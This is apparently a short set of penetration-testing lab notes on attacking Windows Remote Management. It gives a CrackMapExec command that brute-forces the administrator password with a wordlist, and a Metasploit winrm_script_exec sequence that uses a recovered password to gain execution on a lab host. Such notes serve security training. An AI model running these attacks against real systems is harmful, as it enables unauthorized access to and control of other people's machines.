---
icon: windows
description: WinRM brute force and remote execution checks with CrackMapExec and Metasploit.
layout:
  description:
    visible: false
---

# Evil-WinRM - Brute Force

**CrackMapExec** is used to perform brute force attacks on WinRM:

```bash
crackmapexec winrm 10.10.10.10 -u administrator -p /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
```

<figure><img src="../../.gitbook/assets/{21DC79D9-27CE-4F23-8129-A3EC175EB126}.png" alt=""><figcaption></figcaption></figure>

Using **Metasploit** with a module dedicated to WinRM:

```bash
use exploit/windows/winrm/winrm_script_exec
set RHOSTS demo.ine.local
set USERNAME administrator
set PASSWORD tinkerbell
set FORCE_VBS true
exploit
```
